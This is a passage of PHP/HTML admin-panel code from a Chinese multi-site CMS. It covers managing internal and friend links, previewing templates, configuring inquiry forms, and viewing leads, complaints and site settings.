    }).catch(function(){box.innerHTML='<div style="color:#dc2626;font-size:13px;padding:10px 2px">加载失败：网络错误</div>';});
}


      document.addEventListener('DOMContentLoaded', function(){ if(typeof renderHuashu==='function') renderHuashu(); });
      if(document.readyState!=='loading' && typeof renderHuashu==='function') renderHuashu();
      </script>
    <?php endif; ?>
    <?php if ($page === 'links'): ?>
      <div class="card">
        <div class="toolbar"><h3 style="margin:0">内链管理（正文中关键词自动加锚文本）</h3>
          <div style="display:flex;gap:10px;flex-wrap:wrap;align-items:center;flex:1 1 320px;min-width:0;justify-content:flex-end">
            <?php echo dk_list_search($q, ['page' => 'links']); ?>
            <a class="btn btn-primary" href="admin.php?page=link-add">＋ 新增内链</a>
          </div></div>
        <table><thead><tr><th>ID</th><th>作用域</th><th>关键词</th><th>目标URL</th><th>操作</th></tr></thead><tbody>
        <?php
          $iPer = in_array(intval($_GET['iper'] ?? 0), [20, 50, 100, 200], true) ? intval($_GET['iper']) : 50;
          $iPg = max(1, intval($_GET['ip'] ?? 1));
          if ($q !== '') { $st = $pdo->prepare('SELECT COUNT(*) FROM internal_links WHERE keyword LIKE ? OR url LIKE ?'); $st->execute([$ql, $ql]); }
          else { $st = $pdo->query('SELECT COUNT(*) FROM internal_links'); }
          $iTotal = intval($st->fetchColumn());
          $iPages = max(1, (int)ceil($iTotal / $iPer));
          if ($iPg > $iPages) $iPg = $iPages;
          $iOff = ($iPg - 1) * $iPer;
          if ($q !== '') { $st = $pdo->prepare('SELECT * FROM internal_links WHERE keyword LIKE ? OR url LIKE ? ORDER BY site_id,id LIMIT ' . $iPer . ' OFFSET ' . $iOff); $st->execute([$ql, $ql]); }
          else { $st = $pdo->query('SELECT * FROM internal_links ORDER BY site_id,id LIMIT ' . $iPer . ' OFFSET ' . $iOff); }
          $linksRows = $st->fetchAll();
          foreach ($linksRows as $l): ?>
        <tr><td><?php echo $l['id']; ?></td><td><?php echo $l['site_id'] ? '站点#'.$l['site_id'] : '全局'; ?></td>
        <td><?php echo h($l['keyword']); ?></td><td><?php echo h($l['url']); ?></td>
        <td class="row-actions">
          <a href="admin.php?page=link-add&edit_link=<?php echo $l['id']; ?>">编辑</a>
          <a href="admin.php?del_link=<?php echo $l['id']; ?>&csrf=<?php echo csrf_token(); ?>" onclick="return confirm('确认删除？')" style="color:#ef4444">删除</a></td></tr><?php endforeach; ?>
        </tbody></table>
        <?php if ($iPages > 1): ?><?php echo dk_pager($iPg, $iPages, $iTotal, $iOff, $iPer, 'ip', 'page=links', ['perKey' => 'iper', 'q' => $q, 'unit' => '条']); ?><?php endif; ?>
      </div>
    <?php endif; ?>

    <?php if ($page === 'link-add'): ?>
      <div class="card">
        <h3><?php echo $editLink ? '编辑内链' : '新增内链'; ?></h3>
        <form method="post"><?php echo csrf_field(); ?>
          <input type="hidden" name="id" value="<?php echo $editLink['id'] ?? 0; ?>">
          <div class="grid3">
            <div class="field"><label class="f">作用域站点 ID（0=全局）</label><input type="text" name="site_id" value="<?php echo h($editLink['site_id'] ?? 0); ?>"></div>
            <div class="field"><label class="f">关键词</label><input type="text" name="keyword" value="<?php echo h($editLink['keyword'] ?? ''); ?>"></div>
            <div class="field"><label class="f">目标 URL</label><input type="text" name="url" value="<?php echo h($editLink['url'] ?? ''); ?>"></div>
          </div>
          <button class="btn btn-primary" name="save_link" value="1">保存</button>
          <a class="btn btn-line" href="admin.php?page=links">返回列表</a>
        </form>
      </div>
    <?php endif; ?>

    <?php if ($page === 'friends'): ?>
      <?php if (isset($_GET['added'])): ?><div class="alert-ok">已新增 <?php echo intval($_GET['added']); ?> 个友链。</div><?php endif; ?>
      <div class="card">
        <div class="toolbar"><h3 style="margin:0">友链列表（自动展示在全站页脚）</h3>
          <div style="display:flex;gap:10px;flex-wrap:wrap;align-items:center;flex:1 1 320px;min-width:0;justify-content:flex-end">
            <?php echo dk_list_search($q, ['page' => 'friends']); ?>
            <a class="btn btn-primary" href="admin.php?page=friend-add">＋ 添加友链</a>
          </div></div>
        <table><thead><tr><th>ID</th><th>作用域</th><th>名称</th><th>链接</th><th>操作</th></tr></thead><tbody>
        <?php
          // v2026.09.19 性能：友链可能上万条（批量按分站加入），改为分页展示
          $fPerOpts = [40, 80, 160, 400];
          $fPer = in_array(intval($_GET['fper'] ?? 0), $fPerOpts, true) ? intval($_GET['fper']) : 80;
          $fPg = max(1, intval($_GET['fp'] ?? 1));
          $fOff = ($fPg - 1) * $fPer;
          if ($q !== '') {
              $st = $pdo->prepare('SELECT COUNT(*) FROM friend_links WHERE name LIKE ? OR url LIKE ?');
              $st->execute([$ql, $ql]); $fTotal = intval($st->fetchColumn());
              $st = $pdo->prepare('SELECT * FROM friend_links WHERE name LIKE ? OR url LIKE ? ORDER BY site_id,id LIMIT ' . $fPer . ' OFFSET ' . $fOff);
              $st->execute([$ql, $ql]); $fl = $st->fetchAll();
          } else {
              $fTotal = intval($pdo->query('SELECT COUNT(*) FROM friend_links')->fetchColumn());
              $fl = $pdo->query('SELECT * FROM friend_links ORDER BY site_id,id LIMIT ' . $fPer . ' OFFSET ' . $fOff)->fetchAll();
          }
          $fPages = max(1, (int)ceil($fTotal / $fPer));
          foreach ($fl as $l): ?>
        <tr><td><?php echo $l['id']; ?></td><td><?php echo $l['site_id'] ? '站点#'.$l['site_id'] : '全局'; ?></td>
        <td><?php echo h($l['name']); ?></td><td><a href="<?php echo h($l['url']); ?>" target="_blank"><?php echo h($l['url']); ?></a></td>
        <td class="row-actions"><a href="admin.php?del_friend=<?php echo $l['id']; ?>&csrf=<?php echo csrf_token(); ?>" onclick="return confirm('确认删除？')" style="color:#ef4444">删除</a></td></tr><?php endforeach; ?>
        <?php if (empty($fl)): ?><tr><td colspan="5" class="muted" style="text-align:center;padding:22px">还没有友情链接</td></tr><?php endif; ?>
        </tbody></table>
        <?php if ($fPages > 1): ?><?php echo dk_pager($fPg, $fPages, $fTotal, $fOff, $fPer, 'fp', 'page=friends', ['perKey' => 'fper', 'perOpts' => [40, 80, 160, 400], 'q' => $q, 'unit' => '条']); ?><?php endif; ?>
      </div>
    <?php endif; ?>

    <?php if ($page === 'friend-add'): ?>
      <div class="card">
        <h3>添加友链</h3>
        <form method="post"><?php echo csrf_field(); ?>
          <div class="grid3">
            <div class="field"><label class="f">名称</label><input type="text" name="fname" placeholder="如：某某公司"></div>
            <div class="field"><label class="f">链接</label><input type="text" name="furl" placeholder="https://"></div>
            <div class="field"><label class="f">作用域站点 ID（0=全站）</label><input type="text" name="fsite" value="0"></div>
          </div>
          <button class="btn btn-primary" name="save_friend" value="1">添加友链</button>
          <a class="btn btn-line" href="admin.php?page=friends">返回列表</a>
        </form>
      </div>
    <?php endif; ?>

    <?php if ($page === 'friend-batch'): ?>
      <?php if (isset($_GET['added'])): ?><div class="alert-ok">按地区匹配到 <?php echo intval($_GET['matched'] ?? 0); ?> 个分站，新增 <?php echo intval($_GET['added']); ?> 个友链（已存在的自动跳过）。若匹配到 0 个，说明还没有名称包含该地区的分站。</div><?php endif; ?>
      <div class="card">
        <h3>批量加入友链</h3>
        <form method="post" style="margin-bottom:20px"><?php echo csrf_field(); ?>
          <button class="btn btn-line" name="batch_friend_sites" value="1" data-bulk="正在批量加入分站友链…">一键把所有分站加入友链</button>
        </form>
        <form method="post"><?php echo csrf_field(); ?>
          <div class="field"><label class="f">按地区批量加入（选择已建好的地区分站） <button type="button" class="btn btn-line btn-sm" onclick="dkRegionOpen('friendRegions','name')">📋 从省市县选择</button></label>
            <textarea class="mono" id="friendRegions" name="friend_regions" rows="5" placeholder="运城市&#10;太原市"></textarea></div>
          <button class="btn btn-primary" name="batch_friend_regions" value="1" data-bulk="正在按地区批量加入友链…">按地区加入友链</button>
        </form>
        <form method="post" style="margin-top:20px"><?php echo csrf_field(); ?>
          <div class="grid2">
            <div class="field"><label class="f">或选择单个已有站点（站点多时用搜索框查找）</label>
              <input type="text" class="dk-site-search" placeholder="输入站点名称 / 路径 / ID 搜索…" autocomplete="off" style="margin-bottom:6px">
              <select name="pick_site">
                <?php foreach (array_slice($sites, 0, 100) as $s): ?><option value="<?php echo $s['id']; ?>"><?php echo h($s['name']); ?> (#<?php echo $s['id']; ?>)</option><?php endforeach; ?>
              </select></div>
            <div class="field" style="display:flex;align-items:flex-end"><button class="btn btn-primary" name="add_friend_site" value="1">加入友链</button></div>
          </div>
        </form>
      </div>
    <?php endif; ?>

    <?php if ($page === 'templates'): ?>
      <?php
        // v2026.09.20：模板管理 —— 可选模板一览 + 在线预览（用该模板渲染主站首页）
        $tplUse = [];
        try { foreach ($pdo->query('SELECT template, COUNT(*) c FROM sites GROUP BY template') as $r) $tplUse[(string)$r['template']] = intval($r['c']); } catch (Exception $e) {}
        $tplLong = [
          'default' => '站群内容模板：首页 / 栏目 / 文章 / 产品 / 问答 / 单页全功能，结构简洁、加载快，适合批量建站做收录。',
          'blue' => '换肤模板（天蓝）：与 default 完全同布局，仅配色不同。',
          'green' => '换肤模板（翠绿）：与 default 完全同布局，仅配色不同。',
          'purple' => '换肤模板（紫）：与 default 完全同布局，仅配色不同。',
          'mkbiz' => '通用营销型（商务蓝）：企业服务/B2B 首屏，含 Hero、数据、服务、流程、案例、评价、FAQ、转化区；内页回退默认模板，SEO/多语言/询盘全保留。',
          'mktech' => '通用营销型（科技紫）：SaaS/AI/软件首屏，深色渐变+网格背景，含能力、方案、优势、资讯、FAQ、转化区；内页回退默认模板。',
          'mkelegant' => '通用营销型（高端金）：律所/咨询/医疗/教育首屏，米白+墨黑+金、衬线留白，含服务、关于、流程、案例、评价、FAQ、预约区；内页回退默认模板。',
          'doukai' => '官网落地页：仅首页为官网风格（自动注入最新文章区块），文章 / 产品等内页自动回退默认模板。',
        ];
      ?>
      <div class="grid2">
        <?php foreach ($TPL_DESC as $tk => $td): ?>
          <?php if ($tk !== 'default' && !is_dir(__DIR__ . '/templates/' . $tk)) continue; // 只显示本地真实存在的模板：客户版无 doukai 目录，不再列出自用官网落地页 ?>
          <div class="card" style="display:flex;flex-direction:column;gap:10px">
            <h3 style="margin:0"><?php echo h($tk); ?> <span class="badge publish" style="margin-left:8px"><?php echo h($td); ?></span></h3>
            <p class="muted" style="margin:0"><?php echo h($tplLong[$tk] ?? ''); ?></p>
            <p class="muted" style="margin:0">当前使用站点：<b><?php echo intval($tplUse[$tk] ?? 0); ?></b> 个</p>
            <div style="margin-top:auto">
              <a class="btn btn-primary" href="admin.php?page=templates&pv=<?php echo h($tk); ?>" target="_blank">👁 在线预览（新窗口打开）</a>
            </div>
          </div>
        <?php endforeach; ?>
      </div>
      <div class="card">
        <h3>如何给站点换模板</h3>
        <p class="muted" style="margin:0">到「站点列表 → 编辑/换模板」（或「新增/编辑站点」），在「前台模板」下拉框里选择即可；批量建站时也可在「多城市分站」统一指定。切换后立即生效，无需清缓存。</p>
      </div>
    <?php endif; ?>

    <?php if ($page === 'inquiry'): ?>
      <?php if (isset($_GET['saved'])): ?><div class="alert-ok">询盘设置已保存，前台浮窗立即生效。</div><?php endif; ?>
      <div class="card">
        <h3>服务地区显示（浮窗站点名后的「（服务 XX）」写法）</h3>
        <form method="post"><?php echo csrf_field(); ?>
          <input type="hidden" name="save_inquiry_area" value="1">
          <div class="grid2" style="align-items:flex-start">
            <div class="field"><label class="f">地区显示方式</label>
              <select name="service_area_mode">
                <?php $sam = cms_setting('service_area_mode', 'prov_city'); ?>
                <option value="prov_city" <?php echo $sam === 'prov_city' ? 'selected' : ''; ?>>省 + 市（安徽省合肥市政务区 → 服务安徽合肥）</option>
                <option value="city_dist" <?php echo $sam === 'city_dist' ? 'selected' : ''; ?>>市 + 区县（安徽省合肥市政务区 → 服务合肥政务）</option>
                <option value="local" <?php echo $sam === 'local' ? 'selected' : ''; ?>>只显示本级（安徽省合肥市政务区 → 服务政务）</option>
              </select>
            </div>
            <div class="field"><label class="f">后缀（可选，如填「地区」→ 服务政务地区）</label>
              <input type="text" name="service_area_suffix" value="<?php echo h(cms_setting('service_area_suffix', '')); ?>" placeholder="留空则不显示后缀；常用：地区"></div>
          </div>
          <div class="hint" style="margin-bottom:10px">地区名自动从每个分站自己的「省/市/区县」拆分（自动去掉“省/市/区/县”等后缀，并去掉重复的「北京市 北京市」），无需逐个维护。</div>
          <button class="btn btn-primary" name="save_inquiry_area" value="1">保存服务地区设置</button>
        </form>
      </div>
      <div class="card">
        <h3>询盘表单字段（勾选启用 · 可改名 · 可排序）</h3>
        <p class="muted">在需要展示的字段前打勾，填序号决定前后顺序（1 排最前）；前台浮窗表单将按此顺序显示。</p>
        <form method="post"><?php echo csrf_field(); ?>
          <table>
            <thead><tr><th style="width:64px">启用</th><th>字段名称（可改）</th><th style="width:130px">字段键</th><th style="width:90px">排序</th><th style="width:64px">必填</th></tr></thead>
            <tbody>
            <?php
              foreach (cms_inquiry_config() as $cfg) {
                $k = $cfg['k'];
                $en = !empty($cfg['enabled']);
                $lb = $cfg['label'];
                $rq = !empty($cfg['required']);
                $od = intval($cfg['order'] ?? 0);
            ?>
            <tr>
              <td><input type="checkbox" name="en_<?php echo $k; ?>" value="1" <?php echo $en ? 'checked' : ''; ?>></td>
              <td><input type="text" name="lb_<?php echo $k; ?>" value="<?php echo h($lb); ?>"></td>
              <td><code><?php echo h($k); ?></code></td>
              <td><input type="number" name="od_<?php echo $k; ?>" value="<?php echo $od; ?>" min="0"></td>
              <td><input type="checkbox" name="rq_<?php echo $k; ?>" value="1" <?php echo $rq ? 'checked' : ''; ?>></td>
            </tr>
            <?php } ?>
            </tbody>
          </table>
          <button class="btn btn-primary" name="save_inquiry" value="1" style="margin-top:12px">保存表单设置</button>
        </form>
      </div>
    <?php endif; ?>

    <?php if ($page === 'leads'):
      $siteMapL = []; foreach ($sites as $s) $siteMapL[intval($s['id'])] = $s['name'];
      $lPer = in_array(intval($_GET['lper'] ?? 0), [20, 50, 100, 200], true) ? intval($_GET['lper']) : 50;
      $lPg = max(1, intval($_GET['lp'] ?? 1));
      if ($q !== '') { $st = $pdo->prepare('SELECT COUNT(*) FROM leads WHERE name LIKE ? OR phone LIKE ? OR email LIKE ? OR message LIKE ? OR ip LIKE ? OR page_url LIKE ?'); $st->execute([$ql, $ql, $ql, $ql, $ql, $ql]); }
      else { $st = $pdo->query('SELECT COUNT(*) FROM leads'); }
      $leadTotal = intval($st->fetchColumn());
      $lPages = max(1, (int)ceil($leadTotal / $lPer));
      if ($lPg > $lPages) $lPg = $lPages;
      $lOff = ($lPg - 1) * $lPer;
      if ($q !== '') { $st = $pdo->prepare('SELECT * FROM leads WHERE name LIKE ? OR phone LIKE ? OR email LIKE ? OR message LIKE ? OR ip LIKE ? OR page_url LIKE ? ORDER BY id DESC LIMIT ' . $lPer . ' OFFSET ' . $lOff); $st->execute([$ql, $ql, $ql, $ql, $ql, $ql]); $leadRows = $st->fetchAll(); }
      else { $leadRows = $pdo->query('SELECT * FROM leads ORDER BY id DESC LIMIT ' . $lPer . ' OFFSET ' . $lOff)->fetchAll(); }
      // 列表/弹窗字段跟随询盘设置：仅显示已启用的字段；leads 表只存 name/phone/email/message，其余启用也不展示
      $leadFields = [];
      foreach (cms_inquiry_config() as $f) {
        if (empty($f['enabled'])) continue;
        if (!in_array($f['k'], ['name', 'phone', 'email', 'message'], true)) continue;
        $leadFields[] = $f;
      }
      $leadJson = json_encode(array_map(function ($r) use ($siteMapL) {
        return ['id' => $r['id'], 'name' => $r['name'], 'phone' => $r['phone'], 'email' => $r['email'], 'message' => ($r['message'] ?? ''), 'ip' => ($r['ip'] ?? ''), 'page_url' => ($r['page_url'] ?? ''), 'site' => ($siteMapL[intval($r['site_id'])] ?? ('#' . $r['site_id'])), 'time' => $r['created_at']];
      }, $leadRows), JSON_UNESCAPED_UNICODE | JSON_HEX_TAG | JSON_HEX_AMP | JSON_HEX_APOS | JSON_HEX_QUOT);
    ?>
      <div class="card dk-cwrap">
        <div class="toolbar"><h3 style="margin:0">询盘信息</h3><?php echo dk_list_search($q, ['page' => 'leads']); ?></div>
        <table class="dk-fit"><thead><tr><th>ID</th><th>站点</th><th>来源链接</th><?php foreach ($leadFields as $f): ?><th><?php echo h($f['label']); ?></th><?php endforeach; ?><th>客户端IP</th><th>时间</th><th>操作</th></tr></thead><tbody>
        <?php foreach ($leadRows as $r): ?>
        <tr><td><?php echo $r['id']; ?></td><td class="dk-site" title="<?php echo h($siteMapL[intval($r['site_id'])] ?? ''); ?>"><?php echo h($siteMapL[intval($r['site_id'])] ?? ('#' . $r['site_id'])); ?></td>
        <td class="dk-src"><?php $srcL = trim((string)($r['page_url'] ?? '')); if ($srcL !== ''): ?><a href="<?php echo h($srcL); ?>" target="_blank" rel="noopener" title="<?php echo h($srcL); ?>"><?php echo h($srcL); ?></a><?php else: ?><span class="muted">—</span><?php endif; ?></td>
        <?php foreach ($leadFields as $f): $lv = (string)($r[$f['k']] ?? ''); ?><td class="<?php echo $f['k'] === 'message' ? 'dk-ellip' : 'dk-contact'; ?>" title="<?php echo h($lv); ?>"><?php echo h($lv); ?></td><?php endforeach; ?>
        <td><?php echo h($r['ip'] ?? ''); ?></td>
        <td><?php echo h($r['created_at']); ?></td>
        <td class="row-actions"><a href="javascript:;" onclick="dkShowLead(<?php echo $r['id']; ?>)">查看</a> <a href="admin.php?del_lead=<?php echo $r['id']; ?>&csrf=<?php echo csrf_token(); ?>" onclick="return confirm('确认删除这条询盘？不可恢复')" style="color:#ef4444">删除</a></td></tr><?php endforeach; ?>
        <?php if (empty($leadRows)): ?><tr><td colspan="<?php echo 6 + count($leadFields); ?>" class="muted" style="text-align:center;padding:22px">暂无询盘</td></tr><?php endif; ?>
        </tbody></table>
        <?php if ($leadTotal > $lPer): ?><?php echo dk_pager($lPg, $lPages, $leadTotal, $lOff, $lPer, 'lp', 'page=leads', ['perKey' => 'lper', 'q' => $q, 'unit' => '条']); ?><?php endif; ?>
      </div>
      <script>
      var DK_LEADS = <?php echo $leadJson ?: '[]'; ?>;
      var DK_LEAD_FIELDS = <?php echo json_encode($leadFields, JSON_UNESCAPED_UNICODE) ?: '[]'; ?>;
      if (typeof dkEsc !== 'function') { function dkEsc(s){return String(s == null ? '' : s).replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;').replace(/"/g,'&quot;')} }
      function dkShowLead(id){
        for (var i=0;i<DK_LEADS.length;i++){
          if (DK_LEADS[i].id === id){
            var c = DK_LEADS[i];
            var src = (c.page_url || '')
              ? '<a href="' + dkEsc(c.page_url) + '" target="_blank" rel="noopener" style="color:#1d4ed8;word-break:break-all">' + dkEsc(c.page_url) + '</a>'
              : '<span class="muted">—</span>';
            var rows = '';
            for (var j=0;j<DK_LEAD_FIELDS.length;j++){
              var f = DK_LEAD_FIELDS[j], v = c[f.k] || '';
              if (f.k === 'message'){
                rows += '<div style="margin-bottom:10px"><b>' + dkEsc(f.label) + '：</b><div style="margin-top:6px;background:#f8fafc;border:1px solid #e7eaf3;border-radius:8px;padding:12px;white-space:pre-wrap;line-height:1.8">' + dkEsc(v || '—') + '</div></div>';
              } else {
                rows += '<div style="margin-bottom:10px"><b>' + dkEsc(f.label) + '：</b>' + dkEsc(v || '—') + '</div>';
              }
            }
            document.getElementById('dkLeadBody').innerHTML = rows +
              '<div style="margin-bottom:10px"><b>来源链接：</b>' + src + '</div>' +
              '<div style="margin-bottom:10px"><b>站点：</b>' + dkEsc(c.site) + ' ｜ <b>客户端IP：</b>' + dkEsc(c.ip || '—') + '</div>' +
              '<div><b>时间：</b>' + dkEsc(c.time) + '</div>';
            document.getElementById('dkLeadModal').classList.add('on');
            return;
          }
        }
      }
      </script>
      <div class="dk-modal" id="dkLeadModal"><div class="dk-modal-box" style="max-width:720px">
        <h3>询盘详情 <button type="button" class="x" onclick="document.getElementById('dkLeadModal').classList.remove('on')">×</button></h3>
        <div id="dkLeadBody"></div>
        <div style="margin-top:14px;text-align:right"><button class="btn btn-line" onclick="document.getElementById('dkLeadModal').classList.remove('on')">关闭</button></div>
      </div></div>
    <?php endif; ?>

    <?php if ($page === 'complaints'):
      if ($q !== '') { $st = $pdo->prepare('SELECT * FROM complaints WHERE type LIKE ? OR content LIKE ? OR contact LIKE ? OR ip LIKE ? OR page_url LIKE ? ORDER BY id DESC LIMIT 300'); $st->execute([$ql, $ql, $ql, $ql, $ql]); $comps = $st->fetchAll(); }
      else { $comps = $pdo->query('SELECT * FROM complaints ORDER BY id DESC LIMIT 300')->fetchAll(); }
      $siteMapC = []; foreach ($sites as $s) $siteMapC[intval($s['id'])] = $s['name'];
      $cPer = in_array(intval($_GET['cper'] ?? 0), [20, 50, 100, 200], true) ? intval($_GET['cper']) : 50;
      $cPg = max(1, intval($_GET['cp'] ?? 1));
      if ($q !== '') { $st = $pdo->prepare('SELECT COUNT(*) FROM complaints WHERE type LIKE ? OR content LIKE ? OR contact LIKE ? OR ip LIKE ? OR page_url LIKE ?'); $st->execute([$ql, $ql, $ql, $ql, $ql]); }
      else { $st = $pdo->query('SELECT COUNT(*) FROM complaints'); }
      $compTotal = intval($st->fetchColumn());
      $cPages = max(1, (int)ceil($compTotal / $cPer));
      if ($cPg > $cPages) $cPg = $cPages;
      $cOff = ($cPg - 1) * $cPer;
      if ($q !== '') { $st = $pdo->prepare('SELECT * FROM complaints WHERE type LIKE ? OR content LIKE ? OR contact LIKE ? OR ip LIKE ? OR page_url LIKE ? ORDER BY id DESC LIMIT ' . $cPer . ' OFFSET ' . $cOff); $st->execute([$ql, $ql, $ql, $ql, $ql]); $comps = $st->fetchAll(); }
      else { $comps = $pdo->query('SELECT * FROM complaints ORDER BY id DESC LIMIT ' . $cPer . ' OFFSET ' . $cOff)->fetchAll(); }
      // 类型与内容描述分离：优先取 type 列；旧数据兜底从 content 的「【类型】」前缀解析
      $dkCompSplit = function ($r) {
        $type = trim((string)($r['type'] ?? ''));
        $body = (string)($r['content'] ?? '');
        if (preg_match('/^\s*【(.+?)】/', $body, $m)) {
          if ($type === '') $type = $m[1];
          $body = trim(preg_replace('/^\s*【.+?】\s*/', '', $body));
        }
        if ($type === '') $type = '未选择类型';
        return [$type, $body];
      };
      $compJson = json_encode(array_map(function ($r) use ($dkCompSplit, $siteMapC) {
        list($type, $body) = $dkCompSplit($r);
        return ['id' => $r['id'], 'type' => $type, 'content' => $body, 'contact' => $r['contact'], 'ip' => ($r['ip'] ?? ''), 'page_url' => ($r['page_url'] ?? ''), 'status' => $r['status'], 'site' => ($siteMapC[intval($r['site_id'])] ?? ('#' . $r['site_id'])), 'time' => $r['created_at']];
      }, $comps), JSON_UNESCAPED_UNICODE | JSON_HEX_TAG | JSON_HEX_AMP | JSON_HEX_APOS | JSON_HEX_QUOT);
    ?>
      <div class="card dk-cwrap">
        <div class="toolbar"><h3 style="margin:0">投诉 / 举报</h3><?php echo dk_list_search($q, ['page' => 'complaints']); ?></div>
        <table class="dk-fit"><thead><tr><th>ID</th><th>站点</th><th>来源链接</th><th>问题类型</th><th>内容</th><th>联系方式</th><th>客户端IP</th><th>状态</th><th>时间</th><th>操作</th></tr></thead><tbody>
        <?php foreach ($comps as $r):
          list($type, $body) = $dkCompSplit($r);
        ?>
        <tr><td><?php echo $r['id']; ?></td><td class="dk-site" title="<?php echo h($siteMapC[intval($r['site_id'])] ?? ''); ?>"><?php echo h($siteMapC[intval($r['site_id'])] ?? ('#' . $r['site_id'])); ?></td>
        <td class="dk-src"><?php $srcC = trim((string)($r['page_url'] ?? '')); if ($srcC !== ''): ?><a href="<?php echo h($srcC); ?>" target="_blank" rel="noopener" title="<?php echo h($srcC); ?>"><?php echo h($srcC); ?></a><?php else: ?><span class="muted">—</span><?php endif; ?></td>
        <td class="dk-ellip" title="<?php echo h($type); ?>"><b><?php echo h($type); ?></b></td>
        <td class="dk-ellip" title="<?php echo h($body); ?>"><?php echo h($body); ?></td>
        <td class="dk-contact" title="<?php echo h($r['contact']); ?>"><?php echo h($r['contact']); ?></td>
        <td><?php echo h($r['ip'] ?? ''); ?></td>
        <td><span class="badge <?php echo $r['status']?'done':'todo'; ?>"><?php echo $r['status'] ? '已处理' : '未处理'; ?></span></td>
        <td><?php echo h($r['created_at']); ?></td>
        <td class="row-actions">
          <a href="javascript:;" onclick="dkShowComplaint(<?php echo $r['id']; ?>)">查看完整</a>
          <?php if (!$r['status']): ?><a href="admin.php?handle_complaint=<?php echo $r['id']; ?>&csrf=<?php echo csrf_token(); ?>">标记已处理</a><?php endif; ?>
          <a href="admin.php?del_complaint=<?php echo $r['id']; ?>&csrf=<?php echo csrf_token(); ?>" onclick="return confirm('确认删除这条投诉/举报？不可恢复')" style="color:#ef4444">删除</a></td></tr>
        <?php endforeach; ?>
        <?php if (empty($comps)): ?><tr><td colspan="10" class="muted" style="text-align:center;padding:22px">暂无投诉/举报</td></tr><?php endif; ?>
        </tbody></table>
        <?php if ($compTotal > $cPer): ?><?php echo dk_pager($cPg, $cPages, $compTotal, $cOff, $cPer, 'cp', 'page=complaints', ['perKey' => 'cper', 'q' => $q, 'unit' => '条']); ?><?php endif; ?>
      </div>
      <script>
      var DK_COMPLAINTS = <?php echo $compJson ?: '[]'; ?>;
      function dkEsc(s){return String(s == null ? '' : s).replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;').replace(/"/g,'&quot;')}
      function dkShowComplaint(id){
        for (var i=0;i<DK_COMPLAINTS.length;i++){
          if (DK_COMPLAINTS[i].id === id){
            var c = DK_COMPLAINTS[i];
            var src = (c.page_url || '')
              ? '<a href="' + dkEsc(c.page_url) + '" target="_blank" rel="noopener" style="color:#1d4ed8;word-break:break-all">' + dkEsc(c.page_url) + '</a>'
              : '<span class="muted">—</span>';
            document.getElementById('dkCompBody').innerHTML =
              '<div style="margin-bottom:10px"><b>问题类型：</b>' + dkEsc(c.type) + '</div>' +
              '<div style="margin-bottom:10px"><b>内容：</b><div style="margin-top:6px;background:#f8fafc;border:1px solid #e7eaf3;border-radius:8px;padding:12px;white-space:pre-wrap;line-height:1.8">' + dkEsc(c.content) + '</div></div>' +
              '<div style="margin-bottom:10px"><b>来源链接：</b>' + src + '</div>' +
              '<div style="margin-bottom:10px"><b>联系方式：</b>' + dkEsc(c.contact || '—') + '</div>' +
              '<div style="margin-bottom:10px"><b>客户端IP：</b>' + dkEsc(c.ip || '—') + '</div>' +
              '<div style="margin-bottom:10px"><b>站点：</b>' + dkEsc(c.site) + ' ｜ <b>状态：</b>' + (c.status ? '已处理' : '未处理') + '</div>' +
              '<div><b>时间：</b>' + dkEsc(c.time) + '</div>';
            document.getElementById('dkCompModal').classList.add('on');
            return;
          }
        }
      }
      </script>
      <div class="dk-modal" id="dkCompModal"><div class="dk-modal-box" style="max-width:720px">
        <h3>投诉/举报详情 <button type="button" class="x" onclick="document.getElementById('dkCompModal').classList.remove('on')">×</button></h3>
        <div id="dkCompBody"></div>
        <div style="margin-top:14px;text-align:right"><button class="btn btn-line" onclick="document.getElementById('dkCompModal').classList.remove('on')">关闭</button></div>
      </div></div>
    <?php endif; ?>

    <?php if ($page === 'visits'): ?>
      <?php echo dk_visit_render($pdo, $sites); ?>
    <?php endif; ?>

    <?php if ($page === 'crawlers'): ?>
      <?php echo dk_crawler_render($pdo, 'search', $sites); ?>
    <?php endif; ?>

    <?php if ($page === 'crawlers-ai'): ?>
      <?php echo dk_crawler_render($pdo, 'ai', $sites); ?>
    <?php endif; ?>

    <?php if ($page === 'settings'): ?>
      <?php if (isset($_GET['saved'])): ?><div class="alert-ok">基础信息已保存，前台全站生效。</div><?php endif; ?>
      <div class="card">
        <h3>企业信息 / 横幅 / 声明</h3>
        <form method="post"><?php echo csrf_field(); ?>
          <input type="hidden" name="settings_group" value="basic">
          <div class="field"><label class="f">站点地址（主域名）—— 前台所有链接 / canonical / sitemap / 分站地址的生成基准，保存后立即全站生效</label>
            <input type="text" name="base_url" value="<?php echo h(cms_config_base_url()); ?>" placeholder="https://www.example.com">
            <div class="hint">换域名流程：① 先把新域名解析到本主机并在主机面板绑定 → ② 这里填新域名保存 → ③ 旧域名如需继续访问，在主机面板做 301 跳转。只填 <code>https://域名</code>（不带路径）。清空保存 = 回退到安装时写入配置文件的地址。</div></div>
          <div class="field"><label class="f">网站备案号（ICP 备案号，将显示在官网与教程页底部；点击跳转工信部备案管理系统）</label>
            <input type="text" name="icp_beian" value="<?php echo h(cms_setting('icp_beian', '皖ICP备20007850号-8')); ?>" placeholder="如：皖ICP备20007850号-8"></div>
          <div class="grid3">
            <div class="field"><label class="f">企业名称</label><input type="text" name="company_name" value="<?php echo h(cms_setting('company_name', CMS_SITE_TITLE)); ?>"></div>
            <div class="field"><label class="f">联系人</label><input type="text" name="contact_name" value="<?php echo h(cms_setting('contact_name', '')); ?>"></div>
            <div class="field"><label class="f">联系电话</label><input type="text" name="contact_phone" value="<?php echo h(cms_setting('contact_phone', '')); ?>"></div>
          </div>
          <div class="grid2">
            <div class="field"><label class="f">网站横幅主标题</label><input type="text" name="banner_title" value="<?php echo h(cms_setting('banner_title', '')); ?>" placeholder="如：运城市排焊机、对焊机厂家"></div>
            <div class="field"><label class="f">网站横幅副标题</label><input type="text" name="banner_sub" value="<?php echo h(cms_setting('banner_sub', '')); ?>" placeholder="如：主营 排焊机 对焊机"></div>
          </div>
          <div class="field"><label class="f">网站图标 Favicon（浏览器标签页小图标，全站所有页面自动生效）</label>
            <input type="text" name="favicon" value="<?php echo h(cms_favicon()); ?>" placeholder="https://xxx/favicon.ico"></div>
          <div class="field"><label class="f">横幅图（文章列表页 / 文章详情页顶部背景图，每行一个图片 URL；填多张自动轮播，留空则不显示）</label>
